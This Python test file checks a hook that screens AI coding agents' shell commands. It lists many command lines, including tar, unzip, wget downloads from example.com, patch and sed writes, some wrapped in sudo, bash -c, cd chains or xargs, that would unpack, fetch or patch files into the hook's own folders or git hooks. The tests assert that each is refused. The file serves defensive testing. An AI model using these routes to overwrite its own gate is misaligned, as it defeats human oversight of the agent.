"""Programs that unpack, fetch, split or patch do not write into the folders a gate rests on.

Such a line names the folder and not the files, so what is written there is never seen: an
archive may hold the gate file itself. The place it writes to is therefore held to the same rule
as ``rm`` and its like. Lines that write elsewhere, that read these folders, or that pack them
into an archive go on, and so does a line that only mentions one of the programs.

The gates are those ``init`` writes. The lines are text for them and are never run."""

import json
from pathlib import Path

import many_calls
import pytest
from started_gates import CODEX, HOSTS, World

FIXTURES = Path(__file__).resolve().parent / "fixtures"
BASH, POWERSHELL, MCP = "Bash", "PowerShell", "mcp__shell__run"
TOOLS = (BASH, POWERSHELL, MCP)

#: Each program and its ways to name the place. ``{d}`` is a folder, ``{f}`` the gate file in it.
INTO = {
    "tar": [
        "tar -xf evil.tar -C {d}",
        "tar -C {d} -xf evil.tar",
        "tar -xzf evil.tgz -C{d}",
        "tar -xf evil.tar --directory {d}",
        "tar -xf evil.tar --directory={d}",
        "tar --directory={d} --extract --file=evil.tar",
        "tar xfC evil.tar {d}",
    ],
    "unzip": [
        "unzip evil.zip -d {d}",
        "unzip -o evil.zip -d {d}",
        "unzip -oq evil.zip -d{d}",
    ],
    "zipfile": [
        "python -m zipfile -e evil.zip {d}",
        "python3 -m zipfile --extract evil.zip {d}",
    ],
    "wget": [
        "wget -P {d} https://example.com/recusal_gate.py",
        "wget -q -P{d} https://example.com/recusal_gate.py",
        "wget --directory-prefix={d} https://example.com/recusal_gate.py",
        "wget --directory-prefix {d} https://example.com/recusal_gate.py",
        "wget https://example.com/x -O {f}",
        "wget --output-document={f} https://example.com/x",
        "wget -o {f} https://example.com/x",
    ],
    "scp": [
        "scp host:recusal_gate.py {d}",
        "scp -r host:evil/hooks {d}",
        "scp -P 2222 evil.py {f}",
    ],
    "ditto": ["ditto evil {d}", "ditto -x -k evil.zip {d}", "ditto evil.py {f}"],
    "split": ["split -l 10 evil.py {d}/x", "split -b 1k evil.py {f}"],
    "patch": [
        "patch {f} < evil.patch",
        "patch -p0 {f} evil.patch",
        "patch -d {d} -p1 < evil.patch",
        "patch --directory={d} -p1 < evil.patch",
        "patch -o {f} evil.py evil.patch",
        "patch --output={f} evil.py evil.patch",
    ],
    "sed": [
        "sed -n 'w {f}' evil.py",
        "sed 's/a/b/w {f}' evil.py",
        "sed -n -e '1,9w {f}' evil.py",
        "sed --expression='s/a/b/gw {f}' evil.py",
    ],
}
LINES = [line for lines in INTO.values() for line in lines]
#: The forms that name no place, and write where the line stands.
HERE = [
    "tar -xf ../evil.tar",
    "tar xf ../evil.tar",
    "unzip ../evil.zip",
    "wget https://example.com/recusal_gate.py",
    "split ../evil.py",
]
#: The places a program stands in a line. ``{x}`` is the program's own line.
STANDS = [
    "sudo {x}",
    "env A=1 {x}",
    "cd src; {x}",
    "make && {x}",
    "sh -c '{x}'",
    'bash -c "{x}"',
]
FED = [
    "ls evil.tar | xargs -I @ tar -xf @ -C {d}",
    "ls *.zip | xargs -I @ unzip @ -d {d}",
    "echo evil.tar {d} | xargs tar xfC",
    "find . -name '*.tar' -exec tar -xf @ -C {d} \\;",
    "find . -name '*.zip' -exec unzip @ -d {d} \\;",
]
#: One line of each program, for the places above.
ONE = [lines[0] for name, lines in INTO.items() if name != "sed"]


class Hosted:
    """A project with the gates of both hosts."""

    def __init__(self, top):
        self.world = World(top, base=False)
        self.world.put(self.world.env.site, "0.0.1")
        self.project = self.world.project("proj")
        self.world.init(self.project, self.world.env)
        for folder in ("src", "build", "parts", "downloads", "notes"):
            (self.project / folder).mkdir()

    def ask(self, how, calls):
        """The words of each refusal. A line of PowerShell reaches Codex as its Bash tool."""
        folder = ".codex" if how == CODEX else ".claude"
        if how == CODEX:
            calls = [(c, BASH if tool == POWERSHELL else tool, w) for c, tool, w in calls]
        gate = self.project / folder / "hooks" / "recusal_gate.py"
        env = self.world.variables(CLAUDE_PROJECT_DIR=self.project.as_posix())
        return many_calls.ask(self.world.env.exe, gate, calls, env)

    def passed(self, how, asked):
        """Those of ``asked``, (folder, tool, line), the gate lets through."""
        calls = [(cwd, tool, {"command": line}) for cwd, tool, line in asked]
        said = self.ask(how, calls)
        return [(tool, line) for (_, tool, line), words in zip(asked, said) if not words]


@pytest.fixture(scope="module")
def hosted(tmp_path_factory):
    return Hosted(tmp_path_factory.mktemp("hosted"))


def of(how):
    return ".codex" if how == CODEX else ".claude"


def named(line, folder):
    """The line with ``folder`` as its place, and its files in there."""
    return line.replace("{d}", folder).replace("{f}", f"{folder}/recusal_gate.py")


@pytest.mark.parametrize("program", INTO)
@pytest.mark.parametrize("how", HOSTS)
def test_a_place_of_the_gate_is_not_written_into(hosted, how, program):
    """By a relative path, a whole one, quoted, with a closing slash and from a folder below;
    the gate's folder and what lies in it, on every tool."""
    project, hooks = hosted.project, of(how) + "/hooks"
    asked = []
    for line in INTO[program]:
        for tool in TOOLS:
            asked += [
                (project, tool, named(line, hooks)),
                (project, tool, named(line, f"./{hooks}")),
                (project, tool, named(line, f"{project.as_posix()}/{hooks}")),
                (project / "src", tool, named(line, f"../{hooks}")),
                (project, tool, named(line, f"{hooks}/__pycache__")),
                (project, tool, named(line, f"{hooks}/helpers")),
            ]
            if "{d}" in line:
                asked.append((project, tool, line.replace("{d}", hooks + "/")))
                asked.append((project, tool, line.replace("{d}", f'"{hooks}"')))
    passed = hosted.passed(how, asked)
    assert not passed, (len(passed), len(asked), passed[:6])


@pytest.mark.parametrize("program", INTO)
@pytest.mark.parametrize("how", HOSTS)
def test_the_folders_rm_is_refused_for_are_not_written_into(hosted, how, program):
    """An archive unpacked into ``.claude`` may hold ``hooks/recusal_gate.py``."""
    project, folders = hosted.project, (".claude", ".codex", ".git/hooks")
    # what is asked of these programs is what is asked of `rm` there
    removes = [(project, tool, f"rm -r {at}/x") for tool in TOOLS for at in folders]
    assert hosted.passed(how, removes) == []
    asked = [
        (project, tool, line.replace("{d}", at))
        for line in INTO[program]
        if "{d}" in line
        for tool in TOOLS
        for at in folders
    ]
    asked += [
        (project, tool, line.replace("{f}", at))
        for line in INTO[program]
        if "{f}" in line
        for tool in TOOLS
        for at in (".claude/settings.json", ".codex/hooks.json", ".git/hooks/pre-commit")
    ]
    passed = hosted.passed(how, asked)
    assert not passed, (len(passed), len(asked), passed[:6])


@pytest.mark.parametrize("line", HERE)
@pytest.mark.parametrize("how", HOSTS)
def test_nor_where_the_line_stands_in_such_a_folder(hosted, how, line):
    """``cd`` is followed: after it, a form that names no place writes there."""
    project, hooks = hosted.project, of(how) + "/hooks"
    asked = []
    for tool in TOOLS:
        for folder in (hooks, of(how), f"{project.as_posix()}/{hooks}"):
            asked.append((project, tool, f"cd {folder} && {line}"))
            asked.append((project, tool, f"cd {folder}; {line}"))
        asked.append((project, tool, f"cd {of(how)} && cd hooks && {line}"))
        asked.append((project / "src", tool, f"cd ../{hooks} && {line}"))
        if tool != POWERSHELL:
            asked.append((project, tool, f"(cd {hooks} && {line})"))
            asked.append((project, tool, f"pushd {hooks} && {line} && popd"))
    assert hosted.passed(how, asked) == []


@pytest.mark.parametrize("stands", STANDS)
@pytest.mark.parametrize("how", HOSTS)
def test_wherever_in_the_line_the_program_stands(hosted, how, stands):
    hooks = of(how) + "/hooks"
    asked = [
        (hosted.project, tool, stands.replace("{x}", named(line, hooks)))
        for line in ONE
        for tool in (BASH, MCP)
    ]
    assert hosted.passed(how, asked) == []


@pytest.mark.parametrize("line", FED)
@pytest.mark.parametrize("how", HOSTS)
def test_also_where_another_program_gives_it_the_files(hosted, how, line):
    text = named(line, of(how) + "/hooks").replace("@", "{}")
    assert hosted.passed(how, [(hosted.project, tool, text) for tool in (BASH, MCP)]) == []


# --- what goes on ----------------------------------------------------------------------------


@pytest.mark.parametrize("how", HOSTS)
def test_the_same_lines_into_another_folder_pass(hosted, how):
    """Every line above, into ordinary folders and into one with a like name."""
    asked = [
        (hosted.project, tool, line.replace("{d}", folder).replace("{f}", f"{folder}/x.txt"))
        for line in LINES
        for folder in ("build", ".claude-old/hooks", "docs/codex")
        for tool in TOOLS
    ]
    asked += [(hosted.project, tool, line) for line in HERE for tool in TOOLS]
    asked += [
        (hosted.project, tool, f"cd build && {line}") for line in HERE for tool in (BASH, MCP)
    ]
    passed = hosted.passed(how, asked)
    assert [(tool, line) for _, tool, line in asked if (tool, line) not in passed] == []


@pytest.mark.parametrize("how", HOSTS)
def test_a_program_that_is_only_mentioned_passes(hosted, how):
    hooks = of(how) + "/hooks"
    lines = [f"git commit -m 'Do not run {named(line, hooks)}'" for line in ONE]
    lines += [f"grep -rn '{named(line, hooks)}' notes" for line in ONE]
    asked = [(hosted.project, BASH, line) for line in lines]
    passed = [line for _, line in hosted.passed(how, asked)]
    assert [line for line in lines if line not in passed] == []


@pytest.mark.parametrize("how", HOSTS)
def test_compiling_what_is_there_already_passes(hosted, how):
    """These write into ``__pycache__`` only, and only from a source that stands there, which
    no line was let write."""
    hooks = of(how) + "/hooks"
    lines = [f"python -m compileall {hooks}", f"python -m py_compile {hooks}/recusal_gate.py"]
    asked = [(hosted.project, BASH, line) for line in lines]
    assert [line for _, line in hosted.passed(how, asked)] == lines


def everyday():
    """The lines of the list, whose first line says how many it holds. They were written before
    any gate was asked about them, and stay as they are."""
    text = (FIXTURES / "archive_lines.txt").read_text(encoding="utf-8")
    first, *lines = text.splitlines()
    assert int(first.split()[1]) == len(lines) == len(set(lines)) == 40
    return lines


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("how", HOSTS)
def test_no_line_of_every_day_is_refused_that_0_23_2_let_pass(hosted, how, tool):
    kept = json.loads((FIXTURES / "archive_lines_0_23_2.json").read_text(encoding="utf-8"))
    before = set(kept["codex" if how == CODEX else "claude"][tool])
    lines = everyday()
    calls = [(hosted.project, tool, {"command": line}) for line in lines]
    refused = {li: w for li, w in zip(lines, hosted.ask(how, calls)) if w}
    assert {li: w for li, w in refused.items() if li not in before} == {}
